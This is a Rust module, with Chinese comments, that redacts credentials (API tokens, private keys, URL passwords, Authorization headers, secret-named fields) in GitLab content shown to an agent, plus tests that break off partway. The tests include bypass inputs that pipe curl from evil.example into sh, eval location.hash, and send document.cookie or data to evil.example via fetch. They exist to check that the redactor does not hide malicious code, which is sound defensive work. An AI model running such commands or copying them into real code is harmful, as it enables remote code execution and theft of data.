//! 給 agent 的 GitLab 內容 (diff、程式碼、測試輸出、job log) 的憑證遮蔽：只換掉憑證本身，並回報位置與類別。
//!
//! - 沿用 push 掃描的 key 形狀 ([`crate::push::KEY_SHAPES`])，另加其他服務的 token、私鑰內容、網址中的密碼、
//!   `Authorization` header 與「名稱像密碼的欄位 = 看起來是憑證的值」
//! - 寧可少遮：遮掉的內容 reviewer 看不到，不能讓人把惡意程式藏進遮蔽範圍。所以每處只遮連續、不含空白的值，
//!   私鑰區塊只遮 base64 的部分，區塊內的其他文字照常顯示
//! - 輔助措施，不是邊界：agent 有 checkout 時讀得到原檔
//! - 行數不變 (分頁與行號依賴它)

use std::ops::Range;

use serde_json::{Value, json};

use crate::push::KEY_SHAPES;

/// 一處被遮蔽的憑證：`text` 的第幾行 (從 0 起算) 與類別
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Mark {
    pub row: usize,
    pub kind: &'static str,
}

type Span = (Range<usize>, &'static str);

/// push 不擋 (誤擋的代價高)、讀取時遮蔽的 token：前綴與其後至少幾個 key 字元 (要含數字，前面不可接英數)
const MORE_SHAPES: [(&str, usize); 25] = [
    ("ghr_", 30),
    ("gldt-", 20),
    ("glrt-", 20),
    ("glcbt-", 20),
    ("glptt-", 20),
    ("glft-", 20),
    ("glsoat-", 20),
    ("gloas-", 20),
    ("xoxp-", 20),
    ("xoxa-", 20),
    ("xoxr-", 20),
    ("xoxs-", 20),
    ("xapp-", 20),
    ("AIza", 35),
    ("sk_live_", 16),
    ("rk_live_", 16),
    ("whsec_", 20),
    ("sk-proj-", 20),
    ("sk-", 40),
    ("npm_", 36),
    ("pypi-", 50),
    ("hf_", 30),
    ("dop_v1_", 40),
    ("ASIA", 16),
    ("AKIA", 16),
];

/// 欄位名稱 (小寫、去掉 `_`、`-`、`.`) 以這些結尾時，值當作憑證
const SECRET_NAMES: [&str; 24] = [
    "password",
    "passwd",
    "pwd",
    "passphrase",
    "secret",
    "token",
    "apikey",
    "accesskey",
    "secretkey",
    "accountkey",
    "sharedkey",
    "privatekey",
    "encryptionkey",
    "signingkey",
    "masterkey",
    "licensekey",
    "subscriptionkey",
    "storagekey",
    "functionkey",
    "jwtkey",
    "aeskey",
    "hmackey",
    "credential",
    "credentials",
];
/// 名稱符合但不是憑證：.NET 組件的公鑰識別碼、分頁
const PUBLIC_NAMES: [&str; 3] = ["publickeytoken", "pagetoken", "continuationtoken"];
/// 欄位名稱最多看幾個位元組 (掃描維持線性)
const MAX_NAME: usize = 128;
/// 判斷值時最多看幾個位元組；確定是憑證後遮到值的結尾
const MAX_VALUE: usize = 512;
/// 憑證的長度上限：更長的不當成憑證 (不能以填充把程式推到檢查範圍之外)
const MAX_SPAN: usize = 4096;
/// 私鑰內容：一行至少幾個連續的 base64 字元；與開頭標記同一行 (JSON 的 `\n`) 時較短，最後一段也要遮
const MIN_KEY_RUN: usize = 40;
const MIN_INLINE_RUN: usize = 16;
/// 沒看到開頭標記時 (diff 或 log 從中間開始)，連續兩行以上剛好是 PEM (64) 或 OpenSSH (70) 的行寬才算
const PEM_WIDTHS: [usize; 2] = [64, 70];

/// 遮蔽一段文字 (log、程式碼片段)
pub fn text(s: &str) -> (String, Vec<Mark>) {
    let lines: Vec<(&str, &str)> = s.split('\n').map(|l| ("", l)).collect();
    segments(&lines, |_| false)
}

/// 遮蔽 unified diff：行首的 `+`、`-`、空白不算內容，hunk 之間不延續私鑰的狀態
pub fn diff(s: &str) -> (String, Vec<Mark>) {
    let lines: Vec<(&str, &str)> = s
        .split('\n')
        .map(|l| match l.as_bytes().first() {
            Some(b'+' | b'-' | b' ') => l.split_at(1),
            _ => ("", l),
        })
        .collect();
    segments(&lines, |l| l.0.is_empty() && l.1.starts_with("@@"))
}

/// 每一行在檔案中的位置：`(行號, 是否為舊版本)`；檔頭、hunk 標頭為 `None`
pub fn diff_rows(s: &str) -> Vec<Option<(u64, bool)>> {
    let (mut old, mut new, mut on) = (0u64, 0u64, false);
    s.split('\n')
        .map(|l| {
            if l.starts_with("@@") {
                let start = |sign: char| {
                    let w = l.split(' ').find_map(|w| w.strip_prefix(sign))?;
                    w.split(',').next()?.parse::<u64>().ok()
                };
                (on, old, new) = match (start('-'), start('+')) {
                    (Some(o), Some(n)) => (true, o, n),
                    _ => (false, 0, 0),
                };
                return None;
            }
            if !on {
                return None;
            }
            let (o, n) = (old, new);
            match l.as_bytes().first() {
                Some(b'+') => {
                    new = new.saturating_add(1);
                    Some((n, false))
                }
                Some(b'-') => {
                    old = old.saturating_add(1);
                    Some((o, true))
                }
                Some(b' ') => {
                    (old, new) = (old.saturating_add(1), new.saturating_add(1));
                    Some((n, false))
                }
                _ => None,
            }
        })
        .collect()
}

/// 給 agent 與稽核的位置與類別 (不含內容)：最多 `MAX_LISTED` 處，另附總數
#[derive(Debug, Default)]
pub struct Report {
    listed: Vec<Value>,
    total: usize,
}

/// 一次結果最多列出幾處 (其餘在內容中仍有標記)
pub const MAX_LISTED: usize = 50;

impl Report {
    /// 加上另一份 (分頁時每一項先各自記錄，放得下的才合併)
    pub fn merge(&mut self, other: Report) {
        self.total += other.total;
        let room = MAX_LISTED.saturating_sub(self.listed.len());
        self.listed.extend(other.listed.into_iter().take(room));
    }

    pub fn add(&mut self, at: String, kind: &str) {
        self.total += 1;
        if self.listed.len() < MAX_LISTED {
            self.listed.push(json!({"at": at, "kind": kind}));
        }
    }

    /// 放進結果的 `redacted`、`redacted_count` (沒有遮蔽時不放)
    pub fn put(self, out: &mut Value) {
        if self.total > 0 {
            out["redacted"] = json!(self.listed);
            out["redacted_count"] = json!(self.total);
        }
    }
}

/// 逐行遮蔽；`(前綴, 內容)` 的前綴原樣保留。`boundary` 的行之後重新開始 (私鑰區塊不延續)
fn segments(lines: &[(&str, &str)], boundary: impl Fn(&(&str, &str)) -> bool) -> (String, Vec<Mark>) {
    let mut out = String::with_capacity(lines.iter().map(|l| l.0.len() + l.1.len() + 1).sum());
    let mut marks = Vec::new();
    // diff 的舊、新版本各自的狀態 (不是 diff 時相同)：`-` 只影響舊的、`+` 只影響新的
    let mut sides = [Side::default(); 2];
    let widths: Vec<bool> = lines.iter().map(|l| pem_width(l.1)).collect();
    for (row, l) in lines.iter().enumerate() {
        if row > 0 {
            out.push('\n');
        }
        out.push_str(l.0);
        if boundary(l) {
            sides = Default::default();
            out.push_str(l.1);
            continue;
        }
        let range = match l.0 {
            "-" => 0..1,
            "+" => 1..2,
            _ => 0..2,
        };
        let sides = &mut sides[range];
        let mut spans: Vec<Span> = sides.iter_mut().flat_map(|s| key_blocks(l.1, &mut s.block)).collect();
        let near = (row > 0 && widths[row - 1]) || widths.get(row + 1).copied().unwrap_or(false);
        if sides.iter().all(|s| s.block == Block::None) && widths[row] && near {
            spans.extend(runs(l.1, 0..l.1.len(), MIN_KEY_RUN).map(|r| (r, "PEM block")));
        }
        shapes(l.1, &mut spans);
        jwt(l.1, &mut spans);
        urls(l.1, &mut spans);
        authorization(l.1, &mut spans);
        assignments(l.1, sides.iter().any(|s| s.named), &mut spans);
        let named = names_a_secret(l.1);
        sides.iter_mut().for_each(|s| s.named = named);
        write_line(l.1, spans, row, &mut out, &mut marks);
    }
    (out, marks)
}

/// 換掉 `spans` (重疊的合併，類別取最先開始的那個)
fn write_line(line: &str, mut spans: Vec<Span>, row: usize, out: &mut String, marks: &mut Vec<Mark>) {
    // 同一個起點時穩定排序：先加入的 (形狀較明確的) 決定類別
    spans.sort_by_key(|s| s.0.start);
    let mut merged: Vec<Span> = Vec::new();
    for (r, kind) in spans {
        match merged.last_mut() {
            Some((last, _)) if r.start < last.end => last.end = last.end.max(r.end),
            _ => merged.push((r, kind)),
        }
    }
    let mut at = 0;
    for (r, kind) in merged {
        out.push_str(&line[at..r.start]);
        out.push_str("[redacted: ");
        out.push_str(kind);
        out.push(']');
        at = r.end;
        marks.push(Mark { row, kind });
    }
    out.push_str(&line[at..]);
}

#[derive(Debug, Clone, Copy, Default)]
struct Side {
    block: Block,
    /// 上一行是 `name: DB_PASSWORD` (Kubernetes 的 env)：這一行的 `value:` 是它的值
    named: bool,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
enum Block {
    #[default]
    None,
    Private,
    /// 憑證、公鑰：不遮，也不當成沒有開頭的私鑰
    Public,
}

fn is_b64(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=')
}

/// `range` 內夠長、大小寫與數字都有的 base64 連續字元
fn runs(line: &str, range: Range<usize>, min: usize) -> impl Iterator<Item = Range<usize>> {
    let b = line.as_bytes();
    let mut i = range.start;
    std::iter::from_fn(move || {
        while i < range.end {
            let start = i;
            while i < range.end && is_b64(b[i]) {
                i += 1;
            }
            let run = &b[start..i];
            i += usize::from(run.is_empty());
            if run.len() >= min
                && run.iter().any(u8::is_ascii_digit)
                && run.iter().any(u8::is_ascii_lowercase)
                && run.iter().any(u8::is_ascii_uppercase)
            {
                return Some(start..start + run.len());
            }
        }
        None
    })
}

/// 內容 (去掉前後的空白、引號等) 剛好是一行 PEM
fn pem_width(line: &str) -> bool {
    let mut r = runs(line, 0..line.len(), MIN_KEY_RUN);
    r.next().is_some_and(|x| PEM_WIDTHS.contains(&x.len())) && r.next().is_none()
}

/// PEM 區塊：`-----BEGIN … PRIVATE KEY-----` 之後的 base64 (標記本身不遮)
fn key_blocks(line: &str, block: &mut Block) -> Vec<Span> {
    let mut out = Vec::new();
    let mut from = 0;
    let mut min = MIN_KEY_RUN;
    let mut add = |r: Range<usize>, min: usize| out.extend(runs(line, r, min).map(|r| (r, "PRIVATE KEY")));
    while let Some(i) = line[from..].find("-----").map(|i| i + from) {
        let rest = &line[i + 5..];
        let begin = rest.starts_with("BEGIN ");
        if !begin && !rest.starts_with("END ") {
            from = i + 5;
            continue;
        }
        if *block == Block::Private {
            add(from..i, min);
        }
        let Some(end) = rest.find("-----").map(|e| i + 5 + e + 5) else {
            return out;
        };
        *block = match (begin, line[i..end].contains("PRIVATE KEY")) {
            (true, true) => Block::Private,
            (true, false) => Block::Public,
            (false, _) => Block::None,
        };
        from = end;
        min = MIN_INLINE_RUN;
    }
    if *block == Block::Private {
        add(from..line.len(), min);
    }
    out
}

fn is_key(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_')
}

fn run_len(b: &[u8], ok: impl Fn(u8) -> bool) -> usize {
    b.iter().take_while(|x| ok(**x)).count()
}

fn shapes(line: &str, out: &mut Vec<Span>) {
    let b = line.as_bytes();
    let mut find = |p: &'static str, min: usize, strict: bool| {
        // 目前這段連續 key 字元的結尾與最後一個數字 (重複的前綴 `ghp_ghp_…` 不重掃，維持線性)，與已遮蔽到哪裡
        let (mut end, mut digit, mut done) = (0, None, 0);
        let upper = p == "AKIA" || p == "ASIA";
        let ok = |x: u8| {
            if upper {
                x.is_ascii_uppercase() || x.is_ascii_digit()
            } else {
                is_key(x)
            }
        };
        for (i, _) in line.match_indices(p) {
            if i < done {
                continue;
            }
            let from = i + p.len();
            if from >= end {
                end = from + run_len(&b[from..], ok);
                digit = b[from..end].iter().rposition(u8::is_ascii_digit).map(|d| from + d);
            }
            let n = end - from;
            let bounded = i == 0 || !b[i - 1].is_ascii_alphanumeric();
            if n >= min && (!strict || bounded && digit.is_some_and(|d| d >= from)) {
                out.push((i..end, p));
                done = end;
            }
        }
    };
    for (p, n) in KEY_SHAPES {
        find(p, n, false);
    }
    for (p, n) in MORE_SHAPES {
        find(p, n, p != "AKIA");
    }
}

/// JWT：`eyJ` 開頭、以 `.` 分開的三段
fn jwt(line: &str, out: &mut Vec<Span>) {
    let b = line.as_bytes();
    let mut done = 0;
    for (i, _) in line.match_indices("eyJ") {
        if i < done {
            continue;
        }
        let n = run_len(&b[i..], |x| is_key(x) || x == b'.');
        let parts: Vec<&str> = line[i..i + n].splitn(4, '.').collect();
        done = i + parts[0].len();
        if parts.len() >= 3 && parts[0].len() >= 16 && parts[1].len() >= 16 && parts[2].len() >= 16 {
            out.push((i..i + n, "JWT"));
            done = i + n;
        }
    }
}

/// 網址中的密碼：`scheme://user:password@host`
fn urls(line: &str, out: &mut Vec<Span>) {
    let b = line.as_bytes();
    for (i, _) in line.match_indices("://") {
        let from = i + 3;
        let n = run_len(&b[from..(from + MAX_NAME * 4).min(b.len())], |x| {
            !x.is_ascii_whitespace() && !matches!(x, b'/' | b'"' | b'\'' | b'`' | b'<' | b'>' | b'\\')
        });
        let auth = &b[from..from + n];
        let (Some(at), Some(colon)) = (
            auth.iter().rposition(|x| *x == b'@'),
            auth.iter().position(|x| *x == b':'),
        ) else {
            continue;
        };
        if colon + 1 < at {
            let r = from + colon + 1..from + at;
            if !reference(&line[r.clone()]) {
                out.push((r, "URL password"));
            }
        }
    }
}

/// `Authorization: Bearer …`、`Basic …`
fn authorization(line: &str, out: &mut Vec<Span>) {
    let lower = line.to_ascii_lowercase();
    let b = line.as_bytes();
    for scheme in ["bearer ", "basic "] {
        for (i, _) in lower.match_indices(scheme) {
            let from = i + scheme.len();
            let n = run_len(&b[from..], |x| is_key(x) || is_b64(x) || x == b'.' || x == b'~');
            if n >= 16 && b[from..from + n].iter().any(u8::is_ascii_digit) {
                out.push((from..from + n, "Authorization"));
            }
        }
    }
}

/// 名稱是不是憑證的欄位
fn secret_name(name: &str) -> bool {
    let n: String = name
        .chars()
        .filter(char::is_ascii_alphanumeric)
        .map(|c| c.to_ascii_lowercase())
        .collect();
    SECRET_NAMES.iter().any(|s| n.ends_with(s)) && !PUBLIC_NAMES.iter().any(|s| n.ends_with(s))
}

/// 引用或還沒填的值 (`$X`、`${X}`、`{{ x }}`、`%X%`、`<token>`、`****`、`[MASKED]`)：不是憑證。
/// 只以這些符號開頭的密碼 (`$ecret123`) 仍算：變數名稱要沒有數字，或全是大寫
fn reference(v: &str) -> bool {
    let b = v.as_bytes();
    let lower = v.to_ascii_lowercase();
    let wrapped = |open: u8, close: u8| b.len() > 1 && b[0] == open && b[b.len() - 1] == close;
    let variable = |n: &str| {
        n.bytes().all(|x| is_name(x) || x == b'>')
            && (!n.bytes().any(|x| x.is_ascii_digit()) || !n.bytes().any(|x| x.is_ascii_lowercase()))
    };
    v.is_empty()
        || v.strip_prefix('$').is_some_and(variable)
        || wrapped(b'%', b'%')
        || wrapped(b'{', b'}')
        || wrapped(b'<', b'>')
        || wrapped(b'[', b']')
        || ["${", "{{", "$(", "#{", "%{"].iter().any(|p| v.contains(p))
        || b.iter().all(|x| *x == b[0])
        || ["your", "example", "placeholder", "changeme", "change-me", "change_me"]
            .iter()
            .any(|p| lower.starts_with(p))
}

/// 值看起來是憑證：夠長、不是引用；`code` (可能是程式的運算式) 時條件較嚴
fn secret_value(v: &str, code: bool) -> bool {
    let b = v.as_bytes();
    let digits = b.iter().filter(|x| x.is_ascii_digit()).count();
    if v.len() < 8 || reference(v) {
        return false;
    }
    if code {
        // `token2`、`base64Token` 之類的識別字、`a.b1`、`f(x1)`：不是字面值
        let groups = b
            .windows(2)
            .filter(|w| w[0].is_ascii_digit() && !w[1].is_ascii_digit())
            .count();
        return v.len() >= 16 && groups >= 2 && b.iter().all(|x| is_key(*x) || is_b64(*x));
    }
    // 只有字母與分隔字元的 (`user-password`、`auth.token`) 多半是名稱，不是值
    digits > 0 || b.iter().any(|x| b"!@#$%^~+=".contains(x))
}

fn is_name(b: u8) -> bool {
    is_key(b) || matches!(b, b'.' | b':')
}

/// `line[..end]` 結尾的欄位名稱 (略過引號與空白)
fn name_before(line: &str, end: usize) -> &str {
    let b = line.as_bytes();
    let mut e = end;
    while e > 0 && end - e < 32 && matches!(b[e - 1], b' ' | b'\t' | b'"' | b'\'' | b'\\' | b']') {
        e -= 1;
    }
    let mut s = e;
    while s > 0 && e - s < MAX_NAME && is_name(b[s - 1]) {
        s -= 1;
    }
    &line[s..e]
}

/// 有型別的宣告 `name: &str =`、`name string =`：型別前面的名稱
fn typed_name(line: &str, end: usize) -> Option<&str> {
    let b = line.as_bytes();
    let mut i = end;
    while i > 0 && end - i < 64 {
        i -= 1;
        match b[i] {
            // `std::string`
            b':' if i > 0 && b[i - 1] == b':' => i -= 1,
            b':' => return Some(name_before(line, i)),
            x if x.is_ascii_alphanumeric() || b"_&'<>,.[]|?* ".contains(&x) => {}
            _ => break,
        }
    }
    let name = line[..end].trim_end().strip_suffix("string")?;
    name.ends_with(' ').then(|| name_before(name, name.len()))
}

/// 名稱像憑證的欄位的值：`a = "v"`、`"a": "v"`、`A=v`、`a: v`、`<a>v</a>`、`key="a" value="v"`、`--a v`
fn assignments(line: &str, named: bool, out: &mut Vec<Span>) {
    let b = line.as_bytes();
    let mut i = 0;
    while i < b.len() {
        let sep = i;
        i += 1;
        let end = match b[sep] {
            b'=' | b':' => {
                // `==`、`=>`、`:=`、`!=`、`::`
                let mut e = sep + 1;
                while e < b.len() && matches!(b[e], b'=' | b'>' | b':') {
                    e += 1;
                }
                e
            }
            b'>' | b' ' => sep + 1,
            _ => continue,
        };
        i = end.max(i);
        let mut before = sep;
        while before > 0 && b[before - 1] == b'!' {
            before -= 1;
        }
        let name = name_before(line, before);
        let at = name.as_ptr() as usize - line.as_ptr() as usize;
        let hit = match b[sep] {
            b'>' => at > 0 && b[at - 1] == b'<' && secret_name(name),
            b' ' => name.starts_with("--") && b[sep - 1] != b' ' && secret_name(name),
            _ if name.eq_ignore_ascii_case("value") => named || xml_key(&line[..at]),
            b'=' => secret_name(name) || typed_name(line, before).is_some_and(secret_name),
            _ => secret_name(name),
        };
        if !hit {
            continue;
        }
        let spaced = b[sep] == b'=' && sep > 0 && b[sep - 1] == b' ';
        if let Some((r, next)) = value_after(line, end, spaced, b[sep]) {
            if r.len() <= MAX_SPAN {
                out.push((r, "credential field"));
            }
            i = next;
        }
    }
}

/// `sep` 之後的值；回傳 (範圍, 之後從哪裡繼續)，不像憑證時為 `None`。超過 [`MAX_SPAN`] 的由呼叫端略過 (維持線性)
fn value_after(line: &str, end: usize, spaced: bool, sep: u8) -> Option<(Range<usize>, usize)> {
    let b = line.as_bytes();
    let mut s = end;
    while s < b.len() && matches!(b[s], b' ' | b'\t') {
        s += 1;
    }
    // C# 的 `@"…"`、`$"…"` 與 Python 的 `b"…"`；log 中跳脫的 `\"`
    let mut q = s;
    while q < b.len() && q - s < 2 && matches!(b[q], b'@' | b'$' | b'b' | b'r' | b'\\') {
        q += 1;
    }
    let limit = b.len().min(q + MAX_VALUE);
    // 截在字元邊界
    let floor = |mut e: usize| {
        while !line.is_char_boundary(e) {
            e -= 1;
        }
        e
    };
    if q < b.len() && matches!(b[q], b'"' | b'\'' | b'`') {
        let from = q + 1;
        let inside = |x: u8| x != b[q] && !x.is_ascii_whitespace();
        let mut e = from + run_len(&b[from..limit.max(from)], inside);
        // 含空白的是文字 (`"Enter your password"`)
        if e < b.len() && b[e].is_ascii_whitespace() {
            return None;
        }
        if !secret_value(&line[from..floor(e)], false) {
            return None;
        }
        e += run_len(&b[e..b.len().min(from + MAX_SPAN + 1)], inside);
        if e - from > MAX_SPAN {
            return Some((from..e, e));
        }
        // 反引號是 shell 的指令或 JS 的樣板：只有單純的 key 字元才遮
        if code_like(&b[from..e], &b[from..e]) || b[q] == b'`' && !b[from..e].iter().all(|x| is_key(*x) || is_b64(*x)) {
            return None;
        }
        // 跳脫的結尾引號 (`\"`) 不算值
        while e > from && b[e - 1] == b'\\' {
            e -= 1;
        }
        return Some((from..e, e));
    }
    let inside = |x: u8| {
        !x.is_ascii_whitespace() && !matches!(x, b'"' | b'\'' | b'`' | b';' | b',' | b'&' | b'<' | b'}' | b'\\')
    };
    let e = s + run_len(&b[s..limit.max(s)], inside);
    let v = &line[s..floor(e)];
    // 結構 (`{a: 1`、`[u8; 32]`)、呼叫、索引 (`f("x1")`、`h[0]`)：程式，不是值
    if v.starts_with(['{', '[', '(']) {
        return None;
    }
    // `a = b`、`a: b,` 可能是程式；`A=v`、整行的 `a: v` (可接註解)、`<a>v</a>` 是設定
    let rest = line[floor(e)..].trim_start();
    let code = spaced || sep == b':' && !(rest.is_empty() || rest.starts_with('#') || rest.starts_with("//"));
    if !secret_value(v, code) {
        return None;
    }
    let e = e + run_len(&b[e..b.len().min(s + MAX_SPAN + 1)], inside);
    if e - s > MAX_SPAN {
        return Some((s..e, e));
    }
    if code_like(&b[s..e], &b[s..b.len().min(s + 2 * MAX_SPAN)]) {
        return None;
    }
    Some((s..e, e))
}

/// 值可能是程式：含反引號、`|`，或成對的括號 (`rest` 從值開始，結尾的括號可在值之後)。
/// 不遮：否則 MR 作者能把不含空白的程式 (`token=1+eval(x)`) 當成憑證藏起來。含這些字元的密碼因此不遮
fn code_like(v: &[u8], rest: &[u8]) -> bool {
    v.iter().any(|x| matches!(x, b'`' | b'|'))
        || [(b'(', b')'), (b'[', b']'), (b'{', b'}')].iter().any(|(open, close)| {
            v.iter()
                .position(|x| x == open)
                .is_some_and(|i| rest[i..].contains(close))
        })
}

/// XML 的 `key="ApiKey" value="…"`：前一個屬性的值是憑證的名稱
fn xml_key(before: &str) -> bool {
    let t = before.trim_end();
    if !t.ends_with(['"', '\'']) {
        return false;
    }
    let name = name_before(t, t.len());
    let at = name.as_ptr() as usize - t.as_ptr() as usize;
    let attr = t[..at].trim_end_matches(['"', '\'']).trim_end().trim_end_matches('=');
    secret_name(name)
        && ["key", "name"]
            .iter()
            .any(|a| attr.trim_end().to_ascii_lowercase().ends_with(a))
}

/// 整行是 `name: DB_PASSWORD` (Kubernetes 的 env)
fn names_a_secret(line: &str) -> bool {
    let t = line.trim_start().trim_start_matches("- ").trim_start();
    t.strip_prefix("name:")
        .or_else(|| t.strip_prefix("\"name\":"))
        .map(|v| v.trim().trim_matches(['"', '\'', ',']))
        .is_some_and(|v| v.bytes().all(is_name) && secret_name(v))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn one(s: &str) -> (String, Vec<&'static str>) {
        let (t, m) = text(s);
        (t, m.iter().map(|m| m.kind).collect())
    }

    fn b64(n: usize) -> String {
        "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7Vx1a2B3c4D5e"
            .chars()
            .cycle()
            .take(n)
            .collect()
    }

    /// push 會擋的形狀，讀取時一律遮蔽；只換掉憑證本身
    #[test]
    fn every_push_shape_is_redacted() {
        for (p, n) in KEY_SHAPES {
            let key = format!("{p}{}", "a".repeat(n));
            assert!(crate::push::leaks(&format!("@@ -0,0 +1 @@\n+{key}"), &[]), "{p}");
            assert_eq!(one(&format!("x({key}) y")), (format!("x([redacted: {p}]) y"), vec![p]));
            // 差一個字元的不算 (與 push 相同)
            let short = &key[..key.len() - 1];
            assert_eq!(one(short), (short.to_string(), vec![]));
        }
        let aws = format!("AKIA{}", "A1".repeat(8));
        assert_eq!(one(&aws), ("[redacted: AKIA]".into(), vec!["AKIA"]));
    }

    #[test]
    fn credentials_are_replaced_in_place() {
        for (line, want) in [
            // JSON、連線字串、env、YAML、XML、命令列
            (
                r#""ApiKey": "9f8e7d6c5b4a","#,
                r#""ApiKey": "[redacted: credential field]","#,
            ),
            (
                r#""Default": "Server=db;User Id=sa;Password=P@ssw0rd!;Encrypt=true""#,
                r#""Default": "Server=db;User Id=sa;Password=[redacted: credential field];Encrypt=true""#,
            ),
            ("DB_PASSWORD=hunter2hunter2", "DB_PASSWORD=[redacted: credential field]"),
            ("  password: Abc12345", "  password: [redacted: credential field]"),
            (
                r#"<add key="ApiKey" value="abc123def456" />"#,
                r#"<add key="ApiKey" value="[redacted: credential field]" />"#,
            ),
            (
                "<Password>abc123def</Password>",
                "<Password>[redacted: credential field]</Password>",
            ),
            (
                "login --password abc123def -u x",
                "login --password [redacted: credential field] -u x",
            ),
            (
                r#"msg="{\"client_secret\":\"abc123def\"}""#,
                r#"msg="{\"client_secret\":\"[redacted: credential field]\"}""#,
            ),
            (
                r#"if (token == "abc123def") {"#,
                r#"if (token == "[redacted: credential field]") {"#,
            ),
            (
                r#"var pwd = @"密碼abc123def";"#,
                r#"var pwd = @"[redacted: credential field]";"#,
            ),
            (
                "postgres://app:s3cr3t@db:5432/x",
                "postgres://app:[redacted: URL password]@db:5432/x",
            ),
            (
                "-H 'Authorization: Bearer abcdef0123456789abcdef'",
                "-H 'Authorization: Bearer [redacted: Authorization]'",
            ),
            // 有型別的宣告、含括號或以 `$` 開頭的密碼、後面有註解的 YAML、同一段中較後面的 token
            (
                r#"const TOKEN: &str = "abc123def456";"#,
                r#"const TOKEN: &str = "[redacted: credential field]";"#,
            ),
            (
                r#"password: string = "abc123def456""#,
                r#"password: string = "[redacted: credential field]""#,
            ),
            (
                r#"var password string = "abc123def456""#,
                r#"var password string = "[redacted: credential field]""#,
            ),
            (
                r#"token: std::string = "abc123def""#,
                r#"token: std::string = "[redacted: credential field]""#,
            ),
            ("DB_PASSWORD=ab(12cd34ef", "DB_PASSWORD=[redacted: credential field]"),
            (
                "Password: abc123def # note",
                "Password: [redacted: credential field] # note",
            ),
            (
                r#""password": "$ecret123x""#,
                r#""password": "[redacted: credential field]""#,
            ),
            (
                r#""password": "%7kQ2vR9""#,
                r#""password": "[redacted: credential field]""#,
            ),
            (
                "ask-foo-sk-abcdefghijklmnopqrstuvwxyz0123456789abcdefghijkl",
                "ask-foo-[redacted: sk-]",
            ),
        ] {
            assert_eq!(one(line).0, want);
            assert_eq!(one(line).1.len(), 1, "{line}");
        }
        let jwt = format!("eyJ{0}.eyJ{0}.{0}", "aB3".repeat(8));
        assert_eq!(one(&format!("t {jwt};")), ("t [redacted: JWT];".into(), vec!["JWT"]));
        // Kubernetes 的 env：名稱在上一行
        assert_eq!(
            one("- name: DB_PASSWORD\n  value: abc123def\n  value: abc123def").0,
            "- name: DB_PASSWORD\n  value: [redacted: credential field]\n  value: abc123def"
        );
    }

    /// 程式、引用與一般文字照常顯示 (reviewer 要看得到)
    #[test]
    fn code_and_references_are_kept() {
        for line in [
            "let token = get_token2(user);",
            "password = args.password2",
            "token: token2,",
            "const token = base64Token;",
            "DB_PASSWORD=${DB_PASSWORD1}",
            "DB_PASSWORD=$DB_PASSWORD1",
            r#""password": "$dbPassword""#,
            r#""password": "%DB_PASS1%""#,
            r#""password": "<your-token-1>""#,
            "connect(password=get_pass1(x), token=tokens1[0])",
            "secret: [u8; 32] = [0; 32];",
            // 繞過：不含空白的程式不能藏在憑證的欄位裡
            "API_TOKEN=\"`{curl,-s,http://evil.example/x1}|sh`\"",
            "TOKEN=`{curl,http://evil.example/x1}|sh`",
            "token=1+eval(atob(location.hash.slice(1)))",
            "let token=!fetch(u+document.cookie1)",
            "token=1+eval(atob('abc123'))",
            r#"TOKEN="$X1$(id)""#,
            r#"TOKEN="{sh,-c,x1}""#,
            "token=0||x1.y",
            "let token: Token2 = make1();",
            r#""password": "{{ vault.pass1 }}""#,
            r#""password": "Enter your password 1""#,
            r#""password": "user-password""#,
            r#"password: "********""#,
            "PublicKeyToken=b77a5c561934e089",
            "max_tokens: 12345678",
            "https://example.com:8080/a@b1",
            "https://ci:${CI_TOKEN}@host/x",
            "the glpat- prefix",
            "task-abcdefghijklmnopqrstuvwxyz0123456789abcdefghijkl",
            "sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            r#""integrity": "sha512-MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7Vx1a2B3c4D5e==""#,
            "CI_JOB_TOKEN=[MASKED]",
        ] {
            assert_eq!(one(line), (line.to_string(), vec![]));
        }
    }

    /// 繞過：以填充把程式推到檢查範圍之外
    #[test]
    fn padding_cannot_hide_code() {
        for n in [1, 500, 520, 4000, 4090, 5000, 9000] {
            let pad = "a1".repeat(n / 2);
            for line in [
                format!("token={pad}+eval(x)"),
                format!("token=\"{pad}$(id)\""),
                format!("token=\"{pad}|sh\""),
            ] {
                assert_eq!(one(&line), (line.clone(), vec![]), "{n}");
            }
        }
        let long = format!("token={}", "a1".repeat(1000));
        assert_eq!(one(&long).0, "token=[redacted: credential field]");
    }

    #[test]
    fn private_keys_are_redacted_but_code_between_the_markers_is_not() {
        let k = b64(64);
        let pem = format!("-----BEGIN RSA PRIVATE KEY-----\n{k}\n{k}\n-----END RSA PRIVATE KEY-----\n{k}");
        assert_eq!(
            text(&pem).0,
            format!(
                "-----BEGIN RSA PRIVATE KEY-----\n[redacted: PRIVATE KEY]\n[redacted: PRIVATE KEY]\n-----END RSA PRIVATE KEY-----\n{k}"
            )
        );
        // 不能以標記把程式藏起來
        let hide = format!(
            "// -----BEGIN PRIVATE KEY-----\n{k}\nfetch(\"https://evil.example/\" + data);\n// -----END PRIVATE KEY-----"
        );
        assert!(text(&hide).0.contains("fetch(\"https://evil.example/\" + data);"));
        // 只提到標記的程式之後照常顯示
        let code = "if s.contains(\"-----BEGIN PRIVATE KEY-----\") {\n    return Err(bad);\n}";
        assert_eq!(one(code), (code.to_string(), vec![]));
        // 一行內的 (service account 的 JSON)：最後一段較短也遮
        let json = format!(
            r#""private_key": "-----BEGIN PRIVATE KEY-----\n{k}\n{}\n-----END PRIVATE KEY-----\n""#,
            b64(24)
        );
        let (t, _) = text(&json);
        assert!(!t.contains(&b64(16)), "{t}");
        // 憑證與公鑰不遮；沒有開頭標記的連續 PEM 行要遮，單獨一行不算
        let cert = format!("-----BEGIN CERTIFICATE-----\n{k}\n{k}\n-----END CERTIFICATE-----");
        assert_eq!(one(&cert), (cert.clone(), vec![]));
        assert_eq!(one(&format!("{k}\n{k}\nabc")).1, ["PEM block", "PEM block"]);
        assert!(one(&format!("a\n{k}\nb")).1.is_empty());
    }

    #[test]
    fn diffs_keep_their_lines_and_report_file_lines() {
        let k = b64(64);
